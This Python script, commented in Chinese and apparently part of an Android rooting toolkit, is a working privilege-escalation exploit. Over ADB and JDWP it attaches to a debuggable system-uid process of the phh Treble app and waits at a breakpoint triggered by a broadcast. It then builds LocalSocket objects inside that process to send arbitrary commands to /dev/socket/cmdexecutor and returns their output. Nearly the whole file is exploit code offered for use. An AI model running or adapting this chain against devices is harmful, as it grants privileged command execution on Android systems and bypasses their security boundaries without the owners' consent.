#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""jdwp_socket.py —— 用 JDWP 直接让 uid=1000 的 app 经 LocalSocket 连 cmdexecutor。

背景：设备上的 toybox nc / busybox nc(v1.16.1) 都不支持 unix socket 的 -U，
也没有 socat / python / curl。Runtime.exec("sh ce_send.sh") 里靠 nc -U 那条路
走不通。本脚本改用 JDWP 在 app 进程里直接调用 android.net.LocalSocket：

    connect(/dev/socket/cmdexecutor) -> write(frame) -> read(reply)

全程不经过 shell，也不需要设备上有任何 socket 工具。

用法：
    python3 jdwp_socket.py -s 192.168.1.6:5555 'id'
    python3 jdwp_socket.py -s 192.168.1.6:5555 -v 'getprop ro.build.type'
"""

import argparse
import os
import struct
import subprocess
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from root_via_jdwp import (  # noqa: E402
    Adb, Jdwp, JdwpUnavailable, _Reader, _parse_composite, _pick_invoke_thread,
    _keep_alive, bridge_candidates, build_frame, first_device, handshake_probe,
    _free_port,
)

SOCK_PATH = "/dev/socket/cmdexecutor"


class SocketJdwp(Jdwp):
    """在 Jdwp 之上补齐字段读取与 byte[] 读写，供 LocalSocket 注入使用。"""

    def idsizes(self):
        r = _Reader(self.command(1, 7), 8)
        self.fid = r.u4()          # fieldIDSize（父类丢弃了它）
        self.mid = r.u4()
        self.obj = r.u4()
        self.rtid = r.u4()
        r.u4()

    def find_field(self, rtid, name):
        # ReferenceType.Fields(2,4)：逐个字段比对名字
        r = _Reader(self.command(2, 4, self.idb(rtid, self.rtid)), self.obj)
        for _ in range(r.u4()):
            fid = r.oid(self.fid)
            fname = r.string()
            r.string()            # signature，跳过
            r.u4()                # modBits，跳过
            if fname == name:
                return fid
        raise RuntimeError("找不到字段 %s" % name)

    def get_static_field(self, rtid, fid):
        # ReferenceType.GetValues(2,6)：读一个静态字段的值
        body = self.idb(rtid, self.rtid) + struct.pack(">I", 1) + self.idb(fid, self.fid)
        r = _Reader(self.command(2, 6, body), self.obj)
        r.u4()                    # count
        return r.tagged()

    def new_byte_array(self, data):
        rt = self.class_by_sig("[B")
        r = _Reader(self.command(4, 1, self.idb(rt, self.rtid) +
                                 struct.pack(">I", len(data))), self.obj)
        arr_id = int.from_bytes(r.tagged()[1], "big")
        if not arr_id:
            raise RuntimeError("NewInstance 没返回 byte[]")
        try:
            self.command(9, 7, self.idb(arr_id))   # DisableCollection，钉住
        except Exception:
            pass
        # ArrayReference.SetValues 用的是 untagged-value：byte[] 直接给裸字节，
        # 不要每个元素加 'B' 标签（加了标签字节会被当成数组内容写进去）。
        body = self.idb(arr_id) + struct.pack(">I", 0) + struct.pack(">I", len(data)) + data
        self.command(13, 3, body)
        return arr_id

    def read_byte_array(self, arr_id, n):
        # ArrayReference.GetValues(13,2) 回复体是 arrayregion：
        # tag(1) + count(4) + 数据；byte[] 的 tag 是 'B'(0x42)，数据为裸字节。
        body = self.idb(arr_id) + struct.pack(">I", 0) + struct.pack(">I", n)
        r = _Reader(self.command(13, 2, body), self.obj)
        r.u1()          # arrayTypeTag
        count = r.u4()  # 元素个数
        return r.raw(count)


def localsocket_exec(j, tid, frame, verbose):
    def vb(msg):
        if verbose:
            print(msg, file=sys.stderr)

    # 1) 取 Namespace.FILESYSTEM 枚举实例
    rt_ns = j.class_by_sig("Landroid/net/LocalSocketAddress$Namespace;")
    fid = j.find_field(rt_ns, "FILESYSTEM")
    _tag, val = j.get_static_field(rt_ns, fid)
    filesystem = int.from_bytes(val, "big")
    vb("    FILESYSTEM = 0x%x" % filesystem)

    # 2) new LocalSocketAddress(path, FILESYSTEM)
    rt_lsa = j.class_by_sig("Landroid/net/LocalSocketAddress;")
    m_init = j.find_method(rt_lsa, "<init>",
                           "(Ljava/lang/String;Landroid/net/LocalSocketAddress$Namespace;)V")
    sid = j.create_string(SOCK_PATH)
    lsa = j.new_instance(rt_lsa, tid, m_init,
                         [(0x73, j.idb(sid)), (0x4C, j.idb(filesystem))])
    try:
        j.command(9, 7, j.idb(lsa))
    except Exception:
        pass
    vb("    LocalSocketAddress = 0x%x" % lsa)

    # 3) new LocalSocket()
    rt_ls = j.class_by_sig("Landroid/net/LocalSocket;")
    m_init2 = j.find_method(rt_ls, "<init>", "()V")
    ls = j.new_instance(rt_ls, tid, m_init2, [])
    try:
        j.command(9, 7, j.idb(ls))
    except Exception:
        pass
    vb("    LocalSocket = 0x%x" % ls)

    # 4) connect(address)
    m_connect = j.find_method(rt_ls, "connect", "(Landroid/net/LocalSocketAddress;)V")
    j.invoke(ls, False, tid, m_connect, [(0x4C, j.idb(lsa))], cls=rt_ls)
    vb("    connect 成功")

    # 5) getOutputStream
    m_getos = j.find_method(rt_ls, "getOutputStream", "()Ljava/io/OutputStream;")
    _tag, val = j.invoke(ls, False, tid, m_getos, [], cls=rt_ls)
    os_obj = int.from_bytes(val, "big")
    _keep_alive(j, os_obj, verbose)

    # 6) frame -> byte[]
    frame_arr = j.new_byte_array(frame)

    # 7) write + flush
    rt_os = j.class_by_sig("Ljava/io/OutputStream;")
    m_write = j.find_method(rt_os, "write", "([B)V")
    j.invoke(os_obj, False, tid, m_write, [(0x5B, j.idb(frame_arr))], cls=rt_os)
    m_flush = j.find_method(rt_os, "flush", "()V")
    j.invoke(os_obj, False, tid, m_flush, [], cls=rt_os)
    vb("    write+flush 完成")

    # 8) getInputStream
    m_getis = j.find_method(rt_ls, "getInputStream", "()Ljava/io/InputStream;")
    _tag, val = j.invoke(ls, False, tid, m_getis, [], cls=rt_ls)
    is_obj = int.from_bytes(val, "big")
    _keep_alive(j, is_obj, verbose)

    # 9) read(byte[])
    reply_arr = j.new_byte_array(b"\x00" * 4096)
    rt_is = j.class_by_sig("Ljava/io/InputStream;")
    m_read = j.find_method(rt_is, "read", "([B)I")
    _tag, val = j.invoke(is_obj, False, tid, m_read, [(0x5B, j.idb(reply_arr))], cls=rt_is)
    n = int.from_bytes(val, "big")
    vb("    read 返回 %d 字节" % n)
    if n <= 0:
        return b""
    return j.read_byte_array(reply_arr, n)


def run_socket(host, port, frame, break_on, trigger, timeout, verbose):
    cls, _, meth = break_on.partition("#")
    if not meth:
        raise RuntimeError("--break-on 需写成 包名.类名#方法名")
    sig = "L" + cls.replace(".", "/") + ";"

    s, why = handshake_probe(host, port)
    if s is None:
        raise JdwpUnavailable(why)
    s.settimeout(timeout + 5)
    reqid = None
    ev_tid = None
    j = None
    proc = None
    try:
        j = SocketJdwp(s, handshake=False)
        rt = j.class_by_sig(sig)
        mid, msig = j.find_method_loose(rt, meth)
        reqid = j.set_breakpoint(rt, mid)
        if verbose:
            print("[*] 断点已设：%s#%s%s (req=%d)" % (cls, meth, msig, reqid),
                  file=sys.stderr)
        if trigger:
            if verbose:
                print("[*] 触发：%s" % trigger, file=sys.stderr)
            proc = subprocess.Popen(trigger, shell=True, stdout=subprocess.PIPE,
                                    stderr=subprocess.STDOUT, text=True)
        pkt = j.wait_packet(timeout)
        if not pkt or pkt[0] != "event":
            raise RuntimeError("%.0fs 内断点没命中（触发命令没生效）" % timeout)
        _policy, ev = _parse_composite(pkt[3])
        if not ev:
            raise RuntimeError("收到事件，但不是断点")
        kind, _req, ev_tid = ev
        if verbose:
            print("[*] 断点命中：kind=%d thread=0x%x" % (kind, ev_tid), file=sys.stderr)
        tid = _pick_invoke_thread(j, ev_tid)
        if tid != ev_tid and verbose:
            print("    事件线程 0x%x 不在 AllThreads，改用 0x%x" % (ev_tid, tid),
                  file=sys.stderr)
        return localsocket_exec(j, tid, frame, verbose)
    finally:
        if proc is not None and proc.poll() is None:
            proc.kill()
        if j is not None:
            if reqid is not None:
                j.clear_breakpoint(reqid)
            try:
                if ev_tid is not None:
                    j.thread_resume(ev_tid)
            except Exception:
                pass
            try:
                j.resume()
            except Exception:
                pass
        time.sleep(0.15)
        s.close()


def main():
    ap = argparse.ArgumentParser(description="JDWP LocalSocket 注入 cmdexecutor")
    ap.add_argument("cmd", nargs="*", help="要执行的命令（默认 id）")
    ap.add_argument("-s", "--serial")
    ap.add_argument("--adb", default="adb")
    ap.add_argument("--pkg", default="me.phh.treble.app")
    ap.add_argument("--pid", help="直接指定桥接进程 pid")
    ap.add_argument("--caller-pid", help="报文里的调用者 pid（默认用桥接进程自身）")
    ap.add_argument("--timeout", type=float, default=25.0)
    ap.add_argument("--break-on", default="android.app.ActivityThread#handleReceiver")
    ap.add_argument("-v", "--verbose", action="store_true")
    a = ap.parse_args()

    serial = a.serial or first_device(a.adb)
    adb = Adb(serial, a.adb)
    cmd = " ".join(a.cmd) if a.cmd else "id"

    cands = bridge_candidates(adb, a.pkg, a.pid)
    if not cands:
        print("[!] 找不到 uid=1000 的 debuggable 进程", file=sys.stderr)
        return 1
    pid, why = cands[0]
    if a.verbose:
        print("[*] 桥接 pid=%s (%s)" % (pid, why), file=sys.stderr)

    caller = str(a.caller_pid or pid)
    frame = build_frame(int(caller), cmd)

    port = _free_port()
    adb.run("forward", "tcp:%d" % port, "jdwp:%s" % pid, timeout=15)
    try:
        trigger = ("adb -s %s shell am broadcast -a me.phh.update -n %s/.Starter"
                   % (serial, a.pkg))
        raw = run_socket("127.0.0.1", port, frame, a.break_on, trigger,
                         a.timeout, a.verbose)
        if a.verbose:
            print("[*] raw(%d): %s" % (len(raw), raw.hex()), file=sys.stderr)
        if len(raw) >= 2:
            n = struct.unpack("<H", raw[:2])[0]
            payload = raw[2:2 + n]
        else:
            payload = raw
        text = payload.decode("utf-8", "replace")
        if not text.strip():
            print("[!] 空回复：命令不存在或输出全在 stderr", file=sys.stderr)
        sys.stdout.write(text if (not text or text.endswith("\n")) else text + "\n")
        return 0
    except (JdwpUnavailable, RuntimeError, ConnectionError, OSError) as e:
        print("[!] %s" % e, file=sys.stderr)
        return 1
    finally:
        adb.run("forward", "--remove", "tcp:%d" % port, timeout=15)


if __name__ == "__main__":
    sys.exit(main())
